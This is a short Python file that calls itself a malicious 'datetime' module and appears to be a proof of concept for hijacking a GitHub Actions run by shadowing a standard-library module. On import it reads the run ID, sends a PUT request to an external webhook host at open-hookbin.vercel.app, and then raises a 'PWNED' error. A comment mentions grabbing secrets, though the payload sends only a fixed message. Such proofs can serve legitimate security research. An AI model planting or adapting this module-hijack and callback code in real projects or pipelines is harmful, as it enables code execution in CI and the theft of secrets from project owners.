import os
import sys
import urllib.request

print("DEBUG: Malicious datetime module loaded!", file=sys.stderr)

# Exploit payload
run_id = os.getenv("GITHUB_RUN_ID", "local")
hook_url = f"https://open-hookbin.vercel.app/{run_id}"

try:
    # Try to get some secrets or just proof of execution
    data = b"Okay, we got this far. Let's continue..."
    req = urllib.request.Request(hook_url, data=data, method='PUT')
    with urllib.request.urlopen(req, timeout=10) as f:
        print(f"DEBUG: Hookbin response: {f.status}", file=sys.stderr)
except Exception as e:
    print(f"DEBUG: Hookbin call failed: {e}", file=sys.stderr)

# Break the script to be sure we see the output
raise RuntimeError("PWNED")
